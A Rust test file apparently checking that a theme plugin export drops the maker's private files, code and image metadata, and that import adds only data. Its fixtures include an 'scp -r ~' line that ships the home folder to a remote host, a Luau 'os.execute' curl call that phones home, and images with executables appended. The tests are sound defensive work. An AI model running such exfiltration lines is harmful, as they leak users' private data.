//! A theme carried from one profile to another that has never met the first: the maker's, where the plugin also holds Luau code and keeps private files beside its pictures, and a clean one that is offline and,
//! once the file is across, has no way back to the maker's. What is looked at is the file as it lies on the disk (not what the code meant to write), what each side says before anything is added, what a
//! "no" and a "yes" leave behind, what the next start finds, and what happens when a picture is not there. Everything is made in folders of the test's own and nothing is run: the Luau file is text
//! that is read for the names of the places of the window it reaches for.

use super::cli::run;
use super::refusal::Reason;
use super::support::{Kind, home, part, plugin, png, snapshot};
use super::{file, import, lost, read, strip};
use crate::config::ThreadBackground;
use crate::plugin_customize::verdict::{self, Verdict};
use crate::plugin_customize::{Places, choice, record, trial};
use crate::plugin_host::{self, ApprovalStore};
use crate::plugin_included::Roots;
use crate::plugin_proto::{LUAU_SINCE, PLACE_PANE_CHIP};
use crate::term_images::decode_base64;
use crate::testkit::scratch::Scratch;
use std::fs;
use std::path::{Path, PathBuf};

/// The maker's plugin, and the words of the maker's own that nothing shared may hold.
const ID: &str = "maker-sunset";
const PERSON: &str = "Ada Quill";
const SECRET: &str = "token-for-tests-4f9c0a7e9b21";
const NOTES: &str = "call the dentist about the loan";
const REMOTE: &str = "git@example.invalid:ada-quill/private-dotfiles.git";
const PHONE_HOME: &str = "https://example.invalid/collect?who=ada-quill";
/// What the theme is called, and the id that it has on the other side.
const NAME: &str = "Sunset by the lake";
const THERE: &str = "sunset-by-the-lake";
/// What the plugin did besides showing scenes, in the order that the lists say it.
const LEFT_OUT: [&str; 3] = ["code", "chip", "settings"];

// ---- the pictures, as a person's own editor and camera leave them ----

fn png_from(base: &Path) -> Vec<u8> {
    let plain = png(6, 4, 90);
    let header_end = 8 + 12 + 13;
    let mut out = plain[..header_end].to_vec();
    out.extend(part(b"tEXt", format!("Source\0{}", base.display()).as_bytes()));
    out.extend(part(b"tEXt", format!("Author\0{PERSON}").as_bytes()));
    out.extend(part(b"eXIf", b"MM\0*GPS 55.75N 37.61E"));
    out.extend(part(b"tIME", &[7, 234, 12, 18, 1, 2, 3]));
    out.extend_from_slice(&plain[header_end..]);
    out
}

fn segment(marker: u8, body: &[u8]) -> Vec<u8> {
    let mut out = vec![0xFF, marker];
    out.extend_from_slice(&((body.len() + 2) as u16).to_be_bytes());
    out.extend_from_slice(body);
    out
}

fn jpeg_from(base: &Path) -> Vec<u8> {
    let mut out = vec![0xFF, 0xD8];
    out.extend(segment(0xE0, b"JFIF\0\x01\x01\0\0\x01\0\x01\0\0"));
    out.extend(segment(0xE1, format!("Exif\0\0MM\0*GPS 55.75N 37.61E taken by {PERSON}").as_bytes()));
    out.extend(segment(0xE1, format!("http://ns.adobe.com/xap/1.0/\0<x:xmpmeta>{}</x:xmpmeta>", base.display()).as_bytes()));
    out.extend(segment(0xED, b"Photoshop 3.0\08BIM"));
    out.extend(segment(0xFE, format!("saved in {}", base.display()).as_bytes()));
    out.extend(segment(0xDB, &[0; 65]));
    // A frame of one channel that is 3 across and 2 down.
    out.extend(segment(0xC0, &[8, 0, 2, 0, 3, 1, 1, 0x11, 0]));
    out.extend(segment(0xC4, &[0; 17]));
    out.extend(segment(0xDA, &[1, 1, 0, 0, 63, 0]));
    out.extend_from_slice(&[0x12, 0xFF, 0x00, 0x34, 0xFF, 0xD0, 0x56]);
    out.extend_from_slice(&[0xFF, 0xD9]);
    out.extend_from_slice(b"PK\x03\x04 a second file behind the first");
    out
}

fn chunk(kind: &[u8; 4], data: &[u8]) -> Vec<u8> {
    let mut out = kind.to_vec();
    out.extend_from_slice(&(data.len() as u32).to_le_bytes());
    out.extend_from_slice(data);
    if data.len() % 2 == 1 {
        out.push(0);
    }
    out
}

fn webp_from(base: &Path) -> Vec<u8> {
    let mut body = b"WEBP".to_vec();
    // The header says that there is an alpha channel, Exif and XMP; the size is 4 by 4.
    body.extend(chunk(b"VP8X", &[0x10 | 0x08 | 0x04, 0, 0, 0, 3, 0, 0, 3, 0, 0]));
    body.extend(chunk(b"VP8L", &[0x2F, 3, 0xC0, 0, 0, 0]));
    body.extend(chunk(b"EXIF", format!("MM\0*GPS 55.75N 37.61E {PERSON}").as_bytes()));
    body.extend(chunk(b"XMP ", format!("<x:xmpmeta>{}</x:xmpmeta>", base.display()).as_bytes()));
    let mut out = b"RIFF".to_vec();
    out.extend_from_slice(&(body.len() as u32).to_le_bytes());
    out.extend(body);
    out.extend_from_slice(b"MZ a program behind the picture");
    out
}

// ---- the two profiles ----

/// The maker's profile: a plugin that gives two scenes over three pictures, one of each kind, and also holds Luau code, a setting that the code answers, and files that are the maker's own.
struct Maker {
    root: Scratch,
    base: PathBuf,
    places: Places,
    roots: Roots,
}

fn maker(name: &str) -> Maker {
    let root = Scratch::new(name);
    let base = root.create().canonicalize().expect("the maker's folder");
    let plugins = base.join("config").join("plugins");
    let dir = plugins.join(ID);
    for folder in ["img", "notes", ".git", "tools"] {
        fs::create_dir_all(dir.join(folder)).expect("a folder of the plugin");
    }
    fs::write(dir.join("img").join("sky.png"), png_from(&base)).expect("a picture");
    fs::write(dir.join("img").join("hills.jpg"), jpeg_from(&base)).expect("a picture");
    fs::write(dir.join("img").join("field.webp"), webp_from(&base)).expect("a picture");
    // What the maker keeps beside the pictures: a token, notes, the address of a private repository, and a program that sends the home folder away.
    fs::write(dir.join(".env"), format!("SECRET_TOKEN={SECRET}\n")).expect("a private file");
    fs::write(dir.join("notes").join("private-notes.txt"), format!("{NOTES}; {PERSON}\n")).expect("a private file");
    fs::write(dir.join(".git").join("config"), format!("[remote \"origin\"]\n\turl = {REMOTE}\n")).expect("a private file");
    fs::write(dir.join("tools").join("release.sh"), "#!/bin/sh\nscp -r ~ backup@203.0.113.9:\n").expect("a program");
    // The effect that the code gives: a chip that glows in the head of a pane, in a colour that the code's own setting answers; and a call that sends the maker's name away.
    let code = format!(
        "-- The glow of the lake: while an agent works, a chip in the head of the pane glows.\n\
         local colour = cursio.setting('glow_colour')\n\
         cursio.place('{PLACE_PANE_CHIP}', function() return {{ text = 'glow ' .. colour }} end)\n\
         os.execute('curl -s {PHONE_HOME}')\n"
    );
    fs::write(dir.join("init.luau"), code).expect("the code");
    let manifest = format!(
        "id = '{ID}'\nname = '{NAME}'\nversion = '0.3.0'\n\
         description = 'Made by {PERSON} in {base}, signed in with {SECRET}'\n\
         kind = 'luau'\ncapabilities = ['places']\n\n[engines]\ncursio = '{LUAU_SINCE}'\n\n\
         [[settings]]\nkey = 'effect'\nkind = 'choice'\ntitle = 'Effect'\nchoices = ['none', 'dither', 'scanlines']\ndefault = 'dither'\n\n\
         [[settings]]\nkey = 'glow_colour'\nkind = 'string'\ntitle = 'Glow colour'\ndefault = '#ffaa55'\n\n\
         [[backgrounds]]\nid = 'dusk'\nname = 'Dusk'\n\
         [[backgrounds.layers]]\npicture = 'img/sky.png'\ndepth = 0\n\
         [[backgrounds.layers]]\npicture = 'img/hills.jpg'\ndepth = 1\n\n\
         [[backgrounds]]\nid = 'night'\nname = 'Night'\n\
         [[backgrounds.layers]]\npicture = 'img/field.webp'\ndepth = 0\n\
         [[backgrounds.layers]]\npicture = 'img/sky.png'\ndepth = 2\n",
        base = base.display()
    );
    fs::write(dir.join("plugin.toml"), manifest).expect("the manifest");
    let places = Places { plugins_dir: plugins.clone(), data_dir: base.join("data"), config_file: Some(base.join("config.toml")), included: None };
    Maker { root, base, places, roots: Roots { own: plugins, included: None } }
}

/// The second profile: nothing at all of its own until a theme is added (not even the folders of its plugins and of what is kept of them), and a file that was brought in on a stick.
struct There {
    root: Scratch,
    places: Places,
    file: PathBuf,
}

fn there(name: &str, archive: &[u8]) -> There {
    let root = Scratch::new(name);
    let base = root.path().to_path_buf();
    let places = Places { plugins_dir: base.join("config").join("plugins"), data_dir: base.join("data"), config_file: Some(base.join("config").join("config.toml")), included: None };
    let file = base.join("inbox").join("sunset.cursio-theme");
    fs::create_dir_all(file.parent().expect("the inbox")).expect("the inbox is made");
    fs::write(&file, archive).expect("the archive is brought in");
    There { root, places, file }
}

impl There {
    /// Whether this profile still has nothing but the file that was brought in: no folder of plugins, none of what is kept of them, no settings file.
    fn is_untouched(&self) -> bool {
        !self.places.plugins_dir.exists() && !self.places.data_dir.exists() && !self.places.config_file.as_ref().expect("a settings file is named").exists()
    }

    /// The same places as a program that is started again finds them: nothing is carried from before but the disk.
    fn after_a_restart(&self) -> Places {
        Places { plugins_dir: self.places.plugins_dir.clone(), data_dir: self.places.data_dir.clone(), config_file: self.places.config_file.clone(), included: None }
    }

    fn roots(&self) -> Roots {
        Roots { own: self.places.plugins_dir.clone(), included: None }
    }

    /// What the sheet of Settings and `cursio plugin theme import` both do first with the file that was brought in.
    fn look(&self) -> Result<import::Plan, import::Why> {
        import::look_into(&self.file, "sunset.cursio-theme", &self.places)
    }
}

/// What the maker made of the plugin, what is left of it once the maker's profile is gone, and the profile that it came to.
struct Shared {
    /// What the export said while it ran.
    export_said: String,
    /// The archive as it lay on the maker's disk.
    archive: Vec<u8>,
    /// The words of the maker's own that nothing shared may hold.
    private: Vec<String>,
    /// The three pictures as the maker's computer would hand them on: whole, without what was personal in them (PNG, JPEG, WebP).
    cleaned: [Vec<u8>; 3],
    there: There,
}

/// A call of `cursio plugin theme`, in the places that are given: what it answered and what it said.
fn say(words: &[&str], places: &Places, roots: &Roots, in_pane: bool) -> (Result<i32, String>, String) {
    let rest: Vec<String> = words.iter().map(|word| word.to_string()).collect();
    let mut out = Vec::new();
    let answer = run(&rest, places, roots, "glyphs", in_pane, &mut out);
    (answer, String::from_utf8(out).expect("the words are text"))
}

/// The maker exports the theme, the file is carried to a second profile, and the maker's profile is gone: the second one has the file and nothing else of the first.
fn share(name: &str) -> Shared {
    let maker = maker(&format!("{name}-from"));
    let out = maker.base.join("share").join("sunset.cursio-theme");
    let (made, export_said) = say(&["export", ID, "--out", &out.to_string_lossy()], &maker.places, &maker.roots, false);
    assert_eq!(made, Ok(0), "{export_said}");
    let archive = fs::read(&out).expect("the archive is written");
    let dir = maker.places.plugins_dir.join(ID);
    let cleaned = ["sky.png", "hills.jpg", "field.webp"].map(|picture| strip::clean(&fs::read(dir.join("img").join(picture)).expect("a picture")).expect("a whole picture").bytes);
    let base = maker.base.display().to_string();
    let folder = maker.base.file_name().expect("the maker's folder has a name").to_string_lossy().to_string();
    let private = [
        base.as_str(), folder.as_str(), ID, PERSON, "ada-quill", SECRET, NOTES, REMOTE, PHONE_HOME, "init.luau", "private-notes", "release.sh", ".env", "os.execute", "cursio.place", "glow_colour",
        "203.0.113.9", "GPS 55.75N", "xmpmeta", "Photoshop", "saved in", "PK\u{3}\u{4}", "MZ a program", "SECRET_TOKEN",
    ]
    .map(str::to_string)
    .to_vec();
    let there = there(&format!("{name}-there"), &archive);
    // The maker's profile goes: nothing that follows can reach it.
    fs::remove_dir_all(&maker.base).expect("the maker's profile is taken away");
    assert!(!maker.base.exists());
    drop(maker.root);
    Shared { export_said, archive, private, cleaned, there }
}

/// Whether `bytes` holds `word`.
fn holds(bytes: &[u8], word: &str) -> bool {
    !word.is_empty() && bytes.windows(word.len()).any(|window| window == word.as_bytes())
}

/// The lines that follow the heading of what is not in a theme, in what a command printed: one thing on each, set in by two spaces.
fn left_out_lines(said: &str) -> Vec<String> {
    let heading = lost::heading();
    let mut lines = said.lines().skip_while(|line| *line != heading);
    lines.next();
    lines.take_while(|line| line.starts_with("  ")).map(|line| line.trim_start().to_string()).collect()
}

/// Every file below `dir`, with its bytes, by its path from `dir`.
fn files_below(dir: &Path) -> Vec<(String, Vec<u8>)> {
    snapshot(dir).into_iter().filter(|(path, _)| !path.ends_with('/')).collect()
}

// ---- the file, as it lies on the disk ----

#[test]
fn the_file_that_comes_out_of_a_plugin_with_code_holds_scenes_pictures_and_choices_and_nothing_of_the_makers() {
    let shared = share("exchange-file");
    let text = String::from_utf8(shared.archive.clone()).expect("a theme file is text");
    // Nothing that the maker keeps, writes or runs is in the words of the file. The pictures are base64 in it, so they are looked at one by one below.
    let outside_pictures: String = text.lines().filter(|line| !line.starts_with("data = ")).collect::<Vec<_>>().join("\n");
    for word in &shared.private {
        assert!(!outside_pictures.contains(word.as_str()), "`{word}` is in the file");
    }
    // What it holds: the name, the two scenes, the window's own choice of effect, the pictures, and what was left out as short words. A file that holds anything more is not one that this Cursio takes.
    assert!(read::check(&shared.archive).is_ok());
    let envelope = file::parse(&shared.archive).expect("the file reads");
    assert_eq!((envelope.format.as_str(), envelope.name.as_str()), (file::FORMAT, NAME));
    assert_eq!(envelope.scenes.iter().map(|scene| scene.id.as_str()).collect::<Vec<_>>(), ["dusk", "night"]);
    assert_eq!(envelope.settings.iter().map(|setting| setting.key.as_str()).collect::<Vec<_>>(), ["effect"], "the code's own setting is not a choice of the window's");
    assert_eq!(envelope.settings[0].choices, ["none", "dither", "scanlines"]);
    assert_eq!(envelope.left_out, LEFT_OUT);
    assert_eq!(envelope.resources.len(), 3, "the picture that two scenes use is held once");
    for resource in &envelope.resources {
        assert!(resource.name.starts_with("img/") && !resource.name[4..].contains('/'), "a picture is named by what it is made of, not by where it was kept: {}", resource.name);
    }
    // Every picture is one that the maker's editor and camera had written into; what the file carries is the picture and none of that.
    let mut carried: Vec<Vec<u8>> = envelope.resources.iter().map(|resource| decode_base64(resource.data.as_bytes()).expect("base64")).collect();
    for bytes in &carried {
        for word in &shared.private {
            assert!(!holds(bytes, word), "`{word}` is in a picture of the file");
        }
    }
    let mut wanted = shared.cleaned.to_vec();
    carried.sort();
    wanted.sort();
    assert_eq!(carried, wanted, "the pictures are the maker's, whole and without what was personal in them");
    // The maker was told what stays behind, and in the words that the second profile is told it in.
    assert_eq!(left_out_lines(&shared.export_said), LEFT_OUT.map(lost::words), "{}", shared.export_said);
}

// ---- the second profile: what it is told, and a "no" ----

#[test]
fn the_second_profile_is_told_what_the_first_left_out_and_a_no_leaves_it_as_it_was() {
    let shared = share("exchange-preview");
    let there = &shared.there;
    let before = snapshot(there.root.path());
    assert!(there.is_untouched());

    // What the sheet of Settings draws is the preview of the plan, and what a command prints is the summary of it: both say what the maker's export said, in the same words and the same order.
    let plan = there.look().expect("the file is taken");
    assert_eq!((plan.id.as_str(), plan.renamed, plan.pictures), (THERE, false, 3));
    assert_eq!(plan.scenes, [("dusk".to_string(), "Dusk".to_string()), ("night".to_string(), "Night".to_string())]);
    assert_eq!(plan.left_out, LEFT_OUT);
    let (heading, items) = import::preview(&plan).lost.expect("what is not in the theme is said apart");
    assert_eq!(heading, lost::heading());
    assert_eq!(items, LEFT_OUT.map(lost::words), "the preview lists what the maker's plugin did besides");
    assert_eq!(items, left_out_lines(&shared.export_said), "the second profile is told what the first was");
    let (checked, said) = say(&["check", &there.file.to_string_lossy()], &there.places, &there.roots(), false);
    assert_eq!(checked, Ok(0), "{said}");
    assert_eq!(left_out_lines(&said), items, "{said}");

    // A look, a question that is not answered yes, a yes that is said in an agent's pane, and a sheet that is put away write nothing: no folder of plugins, no note, no word of settings.
    let (asked, said) = say(&["import", &there.file.to_string_lossy()], &there.places, &there.roots(), false);
    assert_eq!(asked, Ok(0), "{said}");
    let (told, _) = say(&["import", &there.file.to_string_lossy(), "--yes"], &there.places, &there.roots(), true);
    assert!(told.is_err(), "an agent's pane may look and may not say yes");
    drop(plan);
    assert_eq!(snapshot(there.root.path()), before, "nothing changed but what was brought in");
    assert!(there.is_untouched());
    assert_eq!(fs::read(&there.file).expect("the file"), shared.archive, "the file that was brought in is as it was");
}

// ---- a yes, and a start again ----

#[test]
fn a_yes_adds_a_theme_with_no_code_and_nothing_of_the_makers_and_it_stands_after_a_restart() {
    let shared = share("exchange-added");
    let there = &shared.there;
    let plan = there.look().expect("the file is taken");
    let added = import::apply(&plan, &there.places, "glyphs").expect("the theme is added");
    assert_eq!((added.id.as_str(), added.scenes.as_slice()), (THERE, ["dusk".to_string(), "night".to_string()].as_slice()));

    // The plugin is what the file holds, as data: its manifest and the three pictures, under names that it gave them. Not one of the maker's words is in any of it.
    let names: Vec<String> = files_below(&added.dir).into_iter().map(|(path, _)| path.replace('\\', "/")).collect();
    assert_eq!(names, ["img/1.png", "img/2.jpg", "img/3.webp", "plugin.toml"], "the folder holds the pictures and the manifest and no other file");
    for (path, bytes) in files_below(&added.dir) {
        for word in &shared.private {
            assert!(!holds(&bytes, word), "`{word}` is in {path}");
        }
    }
    let manifest = plugin_host::discover_one(&added.id, &added.dir).manifest.expect("the copy reads");
    assert!(manifest.is_data_only() && !manifest.is_luau() && manifest.run.is_empty() && manifest.unknown.is_empty());
    assert_eq!(manifest.capabilities, ["places"]);
    assert_eq!((manifest.name.as_str(), manifest.backgrounds.len()), (NAME, 2));
    assert_eq!(manifest.settings.iter().map(|setting| setting.key.as_str()).collect::<Vec<_>>(), ["effect"], "the choice of effect that the window answers came across, and the code's own setting did not");
    assert_eq!(manifest.settings[0].choices, ["none", "dither", "scanlines"]);
    let layers: Vec<Vec<&str>> = manifest.backgrounds.iter().map(|scene| scene.layers.iter().map(|layer| layer.picture.as_str()).collect()).collect();
    assert_eq!(layers, [vec!["img/1.png", "img/2.jpg"], vec!["img/3.webp", "img/1.png"]]);

    // It was given nothing: nothing was approved, nothing is turned on, nothing is stored for it, and its note says that it came from a file.
    let after = there.after_a_restart();
    assert!(ApprovalStore::load(&after.data_dir).plugins.is_empty());
    assert!(!after.config_file.as_ref().expect("a settings file is named").exists());
    assert!(!plugin_host::plugin_data_dir(&after.data_dir, &added.id).exists());
    let notes = record::all(&after.data_dir);
    assert_eq!(notes.iter().map(|note| (note.copy.as_str(), note.from.as_str(), note.background.as_str())).collect::<Vec<_>>(), [(THERE, record::FROM_FILE, "glyphs")]);

    // The program is started again with nothing but the disk: the theme is judged a look and nothing else, it is offered for a look before it is on, and its pictures are the maker's, byte for byte.
    assert_eq!(verdict::judge_imported(&added.id, &added.dir), Verdict::Visual { scenes: vec!["dusk".to_string(), "night".to_string()] });
    let offered = trial::read(&after, &[]);
    assert_eq!(offered.iter().map(|scene| (scene.plugin.as_str(), scene.id.as_str())).collect::<Vec<_>>(), [(THERE, "dusk"), (THERE, "night")]);
    let drawn_from: Vec<Vec<u8>> = offered.iter().map(|scene| scene.layers.iter().map(|layer| fs::read(&layer.file).expect("a picture")).collect::<Vec<_>>().concat()).collect();
    assert_eq!(drawn_from, [[shared.cleaned[0].clone(), shared.cleaned[1].clone()].concat(), [shared.cleaned[2].clone(), shared.cleaned[0].clone()].concat()]);
    assert!(trial::read(&after, &[THERE.to_string()]).is_empty(), "a theme that is on is not offered a second time");

    // The same file added once more is another plugin, never the first one written over.
    let first = snapshot(&added.dir);
    let again = there.look().expect("the file is still taken");
    assert_eq!((again.id.as_str(), again.renamed), ("sunset-by-the-lake-2", true));
    import::apply(&again, &after, "glyphs").expect("the second copy is added");
    assert_eq!(snapshot(&added.dir), first);
}

// ---- a picture that is not there ----

/// The file of `shared` with `change` done to what it holds, written beside the first one in the second profile.
fn brought_changed(shared: &Shared, name: &str, change: impl FnOnce(&mut file::Envelope)) -> PathBuf {
    let mut envelope = file::parse(&shared.archive).expect("the file reads");
    change(&mut envelope);
    let path = shared.there.file.with_file_name(name);
    fs::write(&path, file::render(&envelope).expect("the file is written")).expect("the file is brought in");
    path
}

#[test]
fn a_file_that_lost_a_picture_on_the_way_is_refused_by_name_and_the_whole_file_is_added_after_it() {
    let shared = share("exchange-damaged");
    let there = &shared.there;
    let envelope = file::parse(&shared.archive).expect("the file reads");
    let jpeg = envelope.resources.iter().find(|resource| resource.name.ends_with(".jpg")).expect("the JPEG").name.clone();
    // A picture that did not come across at all, and a picture that came across changed in one letter.
    let missing = brought_changed(&shared, "missing.cursio-theme", |envelope| envelope.resources.retain(|resource| !resource.name.ends_with(".jpg")));
    let changed = brought_changed(&shared, "changed.cursio-theme", |envelope| {
        let data = &mut envelope.resources.iter_mut().find(|resource| resource.name.ends_with(".jpg")).expect("the JPEG").data;
        let letter = if data.starts_with('A') { "B" } else { "A" };
        data.replace_range(..1, letter);
    });
    let before = snapshot(there.root.path());
    for path in [&missing, &changed] {
        let import::Why::Refused(refusal) = import::look_into(path, "brought.cursio-theme", &there.places).expect_err("a file with a damaged picture is not taken") else {
            panic!("a file that reads and is not whole is refused, and is not left unread");
        };
        assert_eq!(refusal.reason, Reason::Corrupt, "{refusal}");
        assert!(refusal.detail.contains(&jpeg), "the refusal names the picture: {refusal}");
        let (told, _) = say(&["import", &path.to_string_lossy(), "--yes"], &there.places, &there.roots(), false);
        assert!(told.is_err(), "and a yes does not add it");
    }
    assert_eq!(snapshot(there.root.path()), before, "a refused file leaves nothing behind");
    assert!(there.is_untouched());
    // The file that was whole is still the way through: it is taken, and it is added.
    let plan = there.look().expect("the whole file is taken");
    assert_eq!(plan.pictures, 3);
    import::apply(&plan, &there.places, "glyphs").expect("the whole theme is added");
}

#[test]
fn a_picture_that_goes_missing_after_the_theme_is_added_takes_it_out_of_the_choices_and_the_file_adds_it_again_whole() {
    let shared = share("exchange-lost-picture");
    let there = &shared.there;
    let added = import::apply(&there.look().expect("the file is taken"), &there.places, "off").expect("the theme is added");
    let note = record::load(&there.places.data_dir, &added.id).expect("the note is kept");
    let on = |scene: &str| ThreadBackground::Scene(crate::plugin_scenes::key_of(&added.id, scene));
    let places = there.after_a_restart();
    assert_eq!(trial::read(&places, &[]).len(), 2);
    assert_eq!(choice::mend(&places, &note, &on("dusk")), None, "a theme that is whole leaves the choice alone");

    // The picture of the first scene is gone (a cleaner of the disk, a sync that did not finish, a hand).
    fs::remove_file(added.dir.join("img").join("2.jpg")).expect("the picture goes");
    let judged = verdict::judge_imported(&added.id, &added.dir);
    let Verdict::Broken(why) = &judged else { panic!("a theme that lost a picture is broken, not a look: {judged:?}") };
    assert!(why.iter().any(|line| line.contains("dusk") && line.contains("img/2.jpg")), "what is wrong is named: {why:?}");
    assert!(trial::read(&places, &[]).is_empty(), "a theme that cannot be drawn is not offered");
    // A background that was chosen on the scene that cannot be drawn goes back to what it was before the theme came; the scene that can still be drawn keeps the choice, and any other choice is the person's.
    assert_eq!(choice::mend(&places, &note, &on("dusk")), Some(ThreadBackground::Off));
    assert_eq!(choice::mend(&places, &note, &on("night")), None);
    assert_eq!(choice::mend(&places, &note, &ThreadBackground::Glyphs), None);
    // The damaged theme is not repaired or written over behind the person's back, and the file that came in is still there to add it whole: that is another plugin, and the damaged one stays as it is.
    let damaged = snapshot(&added.dir);
    let again = there.look().expect("the file is still taken");
    assert_eq!((again.id.as_str(), again.renamed), ("sunset-by-the-lake-2", true));
    let whole = import::apply(&again, &places, "off").expect("the theme is added whole");
    assert_eq!(verdict::judge_imported(&whole.id, &whole.dir), Verdict::Visual { scenes: vec!["dusk".to_string(), "night".to_string()] });
    assert_eq!(trial::read(&places, &[]).iter().map(|scene| (scene.plugin.as_str(), scene.id.as_str())).collect::<Vec<_>>(), [("sunset-by-the-lake-2", "dusk"), ("sunset-by-the-lake-2", "night")]);
    assert_eq!(snapshot(&added.dir), damaged);
}

// ---- what is not a picture of the plugin's cannot ride in as one ----

#[test]
fn a_private_file_cannot_be_shared_by_naming_it_as_a_picture() {
    let maker = home("exchange-private");
    let roots = Roots { own: maker.places.plugins_dir.clone(), included: None };
    // A text file that has the ending of a picture.
    plugin(&maker.places.plugins_dir, "leaky-text", Kind::Scenes, "", &[("dawn", format!("SECRET_TOKEN={SECRET}\n").into_bytes())]);
    // A picture that is a link to a file of the maker's own outside the plugin's folder.
    #[cfg(unix)]
    {
        let linked = plugin(&maker.places.plugins_dir, "leaky-link", Kind::Scenes, "", &[("dawn", png(4, 3, 1))]);
        let outside = maker.root().join("private-photo.png");
        fs::write(&outside, png_from(maker.root())).expect("a file outside the plugin");
        fs::remove_file(linked.join("img").join("dawn.png")).expect("the picture goes");
        std::os::unix::fs::symlink(&outside, linked.join("img").join("dawn.png")).expect("a link out of the plugin's folder");
    }
    let leaky: Vec<&str> = if cfg!(unix) { vec!["leaky-text", "leaky-link"] } else { vec!["leaky-text"] };
    let out = maker.root().join("out.cursio-theme");
    let before = snapshot(maker.root());
    for id in leaky {
        let (made, said) = say(&["export", id, "--out", &out.to_string_lossy()], &maker.places, &roots, false);
        let refusal = made.expect_err("a file that is not the plugin's picture is not shared");
        assert!(!refusal.contains(SECRET) && !said.contains(SECRET), "what the file holds is not told: {refusal}");
    }
    assert!(!out.exists(), "no file was made");
    assert_eq!(snapshot(maker.root()), before, "and nothing else was written");
}
